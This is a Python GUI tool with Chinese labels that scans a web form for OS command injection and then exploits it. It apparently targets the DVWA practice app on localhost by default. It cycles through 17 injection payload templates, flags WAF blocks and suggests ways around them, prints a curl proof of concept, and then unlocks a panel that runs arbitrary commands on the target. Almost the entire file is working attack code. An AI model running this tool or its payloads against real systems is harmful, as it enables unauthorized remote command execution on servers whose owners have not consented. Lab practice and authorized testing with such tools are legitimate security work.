import tkinter as tk
from tkinter import ttk, scrolledtext
import requests
import threading
import re
import html as htmllib


DEFAULT_URL = "http://127.0.0.1/vulnerabilities/exec/"
DEFAULT_COOKIE = "PHPSESSID=dfdcidmcum1pnlbrm3g36t5am4; security=low"

# 全量检测向量：(payload模板, 描述)
# {CMD} 占位符替换为实际探测命令
VECTORS = [
    ("127.0.0.1&&{CMD}",      "&&  无空格（Windows/Linux）"),
    ("127.0.0.1&{CMD}",       "&   单&（Windows）"),
    ("127.0.0.1 && {CMD}",    "&&  有空格"),
    ("127.0.0.1 & {CMD}",     "&   有空格（Windows）"),
    ("127.0.0.1|{CMD}",       "|   管道无空格"),
    ("127.0.0.1 | {CMD}",     "|   管道有空格"),
    ("127.0.0.1||{CMD}",      "||  或运算无空格"),
    ("127.0.0.1 || {CMD}",    "||  或运算有空格"),
    ("127.0.0.1;{CMD}",       ";   分号（Linux）"),
    ("127.0.0.1\n{CMD}",      "\\n 换行符（Linux）"),
    ("127.0.0.1%0a{CMD}",     "%0a URL换行符"),
    ("127.0.0.1`{CMD}`",      "反引号（Linux）"),
    ("127.0.0.1$({CMD})",     "$()  命令替换（Linux）"),
    ("{CMD}",                  "无前缀直接执行"),
    ("| {CMD}",                "|    仅管道"),
    ("& {CMD}",                "&    仅&"),
    ("; {CMD}",                ";    仅分号"),
]

PROBE_CMD = "echo VULN_MARK_12345"
PROBE_MARK = "VULN_MARK_12345"

WAF_KEYWORDS = ["forbidden", "blocked", "waf", "firewall", "illegal",
                 "not allowed", "detected", "violation", "access denied"]


def parse_cookies(s: str) -> dict:
    result = {}
    for part in s.split(";"):
        part = part.strip()
        if "=" in part:
            k, v = part.split("=", 1)
            result[k.strip()] = v.strip()
    return result


def decode_resp(resp) -> str:
    for enc in ("gbk", "utf-8"):
        try:
            return resp.content.decode(enc)
        except Exception:
            pass
    return resp.content.decode("utf-8", errors="replace")


def extract_pre(text: str) -> str:
    m = re.search(r"<pre>(.*?)</pre>", text, re.S | re.I)
    if m:
        return htmllib.unescape(m.group(1)).strip()
    return ""


class ExecTool:
    def __init__(self, root):
        self.root = root
        self.root.title("命令执行漏洞检测工具")
        self.root.geometry("820x720")
        self.root.resizable(False, False)

        self.session = None
        self.vuln_vectors = []   # [(sep_template, desc)]
        self._build_ui()

    def _build_ui(self):
        pad = {"padx": 10, "pady": 5}

        cfg = ttk.LabelFrame(self.root, text="目标配置")
        cfg.pack(fill="x", **pad)

        ttk.Label(cfg, text="目标 URL:").grid(row=0, column=0, sticky="w", padx=6, pady=4)
        self.url_var = tk.StringVar(value=DEFAULT_URL)
        ttk.Entry(cfg, textvariable=self.url_var, width=78).grid(row=0, column=1, padx=6, pady=4)

        ttk.Label(cfg, text="Cookie:  ").grid(row=1, column=0, sticky="w", padx=6, pady=4)
        self.cookie_var = tk.StringVar(value=DEFAULT_COOKIE)
        ttk.Entry(cfg, textvariable=self.cookie_var, width=78).grid(row=1, column=1, padx=6, pady=4)

        btn_frame = ttk.Frame(self.root)
        btn_frame.pack(fill="x", padx=10, pady=4)
        self.detect_btn = ttk.Button(btn_frame, text="开始检测", command=self._start_detect)
        self.detect_btn.pack(side="left", padx=4)
        ttk.Button(btn_frame, text="清空日志", command=self._clear_log).pack(side="left", padx=4)
        self.status_var = tk.StringVar(value="就绪")
        ttk.Label(btn_frame, textvariable=self.status_var, foreground="gray").pack(side="left", padx=10)

        self.progress = ttk.Progressbar(self.root, mode="determinate", maximum=len(VECTORS))
        self.progress.pack(fill="x", padx=10, pady=2)

        log_frame = ttk.LabelFrame(self.root, text="检测日志")
        log_frame.pack(fill="both", expand=True, **pad)
        self.log = scrolledtext.ScrolledText(log_frame, state="disabled", height=18, font=("Consolas", 9))
        self.log.pack(fill="both", expand=True, padx=4, pady=4)
        self.log.tag_config("success", foreground="green")
        self.log.tag_config("fail",    foreground="gray")
        self.log.tag_config("waf",     foreground="orange")
        self.log.tag_config("error",   foreground="red")
        self.log.tag_config("info",    foreground="blue")
        self.log.tag_config("poc",     foreground="purple")
        self.log.tag_config("header",  font=("Consolas", 10, "bold"))

        # 命令执行区（漏洞确认后解锁）
        self.cmd_frame = ttk.LabelFrame(self.root, text="命令执行（漏洞利用）— 检测到漏洞后解锁")
        self.cmd_frame.pack(fill="x", padx=10, pady=5)

        ttk.Label(self.cmd_frame, text="命令:").grid(row=0, column=0, sticky="w", padx=6, pady=4)
        self.cmd_var = tk.StringVar(value="whoami")
        self.cmd_entry = ttk.Entry(self.cmd_frame, textvariable=self.cmd_var, width=58, state="disabled")
        self.cmd_entry.grid(row=0, column=1, padx=6, pady=4)
        self.exec_btn = ttk.Button(self.cmd_frame, text="执行", command=self._run_cmd, state="disabled")
        self.exec_btn.grid(row=0, column=2, padx=6)

        self.cmd_output = scrolledtext.ScrolledText(
            self.cmd_frame, height=6, font=("Consolas", 9), state="disabled"
        )
        self.cmd_output.grid(row=1, column=0, columnspan=3, padx=6, pady=4, sticky="ew")
        self.cmd_frame.columnconfigure(1, weight=1)

    # ---------------------------------------------------------------- helpers

    def _log(self, msg, tag=""):
        self.log.config(state="normal")
        self.log.insert("end", msg + "\n", tag)
        self.log.see("end")
        self.log.config(state="disabled")

    def _clear_log(self):
        self.log.config(state="normal")
        self.log.delete("1.0", "end")
        self.log.config(state="disabled")

    def _unlock_exec(self):
        self.cmd_entry.config(state="normal")
        self.exec_btn.config(state="normal")

    # ---------------------------------------------------------------- detect

    def _start_detect(self):
        self.detect_btn.config(state="disabled")
        self.vuln_vectors.clear()
        self.progress["value"] = 0
        self.session = requests.Session()
        self.session.cookies.update(parse_cookies(self.cookie_var.get()))
        self.session.headers.update({
            "User-Agent": "Mozilla/5.0",
            "Referer": self.url_var.get(),
        })
        threading.Thread(target=self._detect_thread, daemon=True).start()

    def _detect_thread(self):
        url = self.url_var.get().strip()
        self.root.after(0, lambda: self.status_var.set("检测中..."))
        self.root.after(0, lambda: self._log("=" * 62, "header"))
        self.root.after(0, lambda: self._log(f"[*] 目标: {url}", "info"))
        self.root.after(0, lambda: self._log(f"[*] 共 {len(VECTORS)} 个检测向量，探测命令: {PROBE_CMD}", "info"))
        self.root.after(0, lambda: self._log("=" * 62, "header"))

        waf_hits = []

        for i, (tmpl, desc) in enumerate(VECTORS):
            payload = tmpl.replace("{CMD}", PROBE_CMD)
            try:
                resp = self.session.post(
                    url,
                    data={"ip": payload, "Submit": "Submit"},
                    timeout=12,
                )
                body = decode_resp(resp)
                output = extract_pre(body)
                status = resp.status_code

                # WAF 判断
                body_lower = body.lower()
                is_waf = status in (403, 406, 418, 429, 503) or \
                         any(w in body_lower for w in WAF_KEYWORDS)

                if is_waf:
                    waf_hits.append((tmpl, desc, status))
                    msg = f"[WAF] {desc}  HTTP {status}"
                    self.root.after(0, lambda m=msg: self._log(m, "waf"))
                elif PROBE_MARK in output:
                    self.vuln_vectors.append((tmpl, desc))
                    msg = f"[+] 漏洞存在  {desc}"
                    self.root.after(0, lambda m=msg: self._log(m, "success"))
                else:
                    msg = f"[-] 无效      {desc}"
                    self.root.after(0, lambda m=msg: self._log(m, "fail"))

            except requests.exceptions.Timeout:
                msg = f"[T] 超时跳过  {desc}"
                self.root.after(0, lambda m=msg: self._log(m, "fail"))
            except Exception as e:
                msg = f"[!] 异常       {desc}  {e}"
                self.root.after(0, lambda m=msg: self._log(m, "error"))

            self.root.after(0, lambda v=i + 1: self.progress.configure(value=v))

        self.root.after(0, lambda: self._finish(waf_hits, url))

    def _finish(self, waf_hits, url):
        self._log("=" * 62, "header")

        if waf_hits:
            self._log(f"[!] 检测到 WAF / 安全过滤，触发 {len(waf_hits)} 次：", "waf")
            for tmpl, desc, status in waf_hits:
                self._log(f"    {desc}  HTTP {status}", "waf")
            self._log("    绕过思路：编码（%26 %7c）/ 大小写混淆 / 空白字符替换 / 分块传输", "waf")

        if self.vuln_vectors:
            best_tmpl, best_desc = self.vuln_vectors[0]
            self._log(f"\n[+] 共发现 {len(self.vuln_vectors)} 个可利用向量：", "success")
            for tmpl, desc in self.vuln_vectors:
                example = tmpl.replace("{CMD}", "whoami")
                self._log(f"    {desc}", "success")
                self._log(f"      示例: ip={example}", "success")

            self._log("\n[POC]", "poc")
            poc_example = best_tmpl.replace("{CMD}", "whoami")
            self._log(f"  URL    : {url}", "poc")
            self._log(f"  方法   : POST", "poc")
            self._log(f"  参数   : ip={poc_example}&Submit=Submit", "poc")
            self._log(f"  最优   : {best_desc}", "poc")
            self._log(f"  curl   : curl -X POST \"{url}\" \\", "poc")
            self._log(f"             -b \"{self.cookie_var.get()}\" \\", "poc")
            self._log(f"             -d \"ip={poc_example}&Submit=Submit\"", "poc")

            self._log("\n[*] 命令执行窗口已解锁", "info")
            self._unlock_exec()
            self.status_var.set(f"漏洞确认 — {len(self.vuln_vectors)} 个向量可用")
        else:
            self._log("[*] 未发现可利用的命令执行漏洞", "info")
            self.status_var.set("检测完成 — 未发现漏洞")

        self._log("=" * 62, "header")
        self.detect_btn.config(state="normal")

    # ---------------------------------------------------------------- exec cmd

    def _run_cmd(self):
        cmd = self.cmd_var.get().strip()
        if not cmd or not self.vuln_vectors:
            return

        best_tmpl, _ = self.vuln_vectors[0]
        payload = best_tmpl.replace("{CMD}", cmd)
        url = self.url_var.get().strip()

        self.cmd_output.config(state="normal")
        self.cmd_output.delete("1.0", "end")
        self.cmd_output.insert("end", f"$ {cmd}\n")
        self.cmd_output.config(state="disabled")
        self.exec_btn.config(state="disabled")

        def run():
            try:
                resp = self.session.post(
                    url,
                    data={"ip": payload, "Submit": "Submit"},
                    timeout=15,
                )
                output = extract_pre(decode_resp(resp))
                if not output:
                    output = "(无输出或解析失败)"
            except Exception as e:
                output = f"请求异常: {e}"

            def show():
                self.cmd_output.config(state="normal")
                self.cmd_output.insert("end", output + "\n")
                self.cmd_output.see("end")
                self.cmd_output.config(state="disabled")
                self.exec_btn.config(state="normal")

            self.root.after(0, show)

        threading.Thread(target=run, daemon=True).start()


if __name__ == "__main__":
    root = tk.Tk()
    ExecTool(root)
    root.mainloop()
